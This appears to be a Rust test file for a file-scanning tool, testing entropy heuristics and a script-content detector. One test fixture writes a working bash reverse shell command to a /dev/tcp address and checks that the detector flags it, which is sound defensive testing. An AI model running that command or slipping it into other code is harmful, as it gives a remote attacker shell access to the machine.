use std::io::Write;
use tempfile::NamedTempFile;

#[path = "../src/report.rs"]
mod report;
#[path = "../src/heuristics.rs"]
mod heuristics;

#[test]
fn test_low_entropy_clean() {
    let data = vec![0u8; 1024];
    let entropy = heuristics::shannon_entropy(&data);
    assert!(entropy < 1.0, "entropy was {entropy}");
}

#[test]
fn test_high_entropy_random() {
    let data: Vec<u8> = (0u8..=255u8).cycle().take(2048).collect();
    let entropy = heuristics::shannon_entropy(&data);
    assert!(entropy > 7.0, "entropy was {entropy}");
}

#[test]
fn test_suspicious_script_detection() {
    let mut f = NamedTempFile::with_suffix(".sh").unwrap();
    writeln!(f, "#!/bin/bash").unwrap();
    writeln!(f, "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1").unwrap();

    let detections = heuristics::check_script_content(f.path()).unwrap();
    assert!(
        detections.iter().any(|d| d.name == "Bash-TCP-Shell"),
        "expected Bash-TCP-Shell detection"
    );
}

#[test]
fn test_clean_script_no_detection() {
    let mut f = NamedTempFile::with_suffix(".sh").unwrap();
    writeln!(f, "#!/bin/bash").unwrap();
    writeln!(f, "echo 'hello world'").unwrap();

    let detections = heuristics::check_script_content(f.path()).unwrap();
    assert!(detections.is_empty());
}
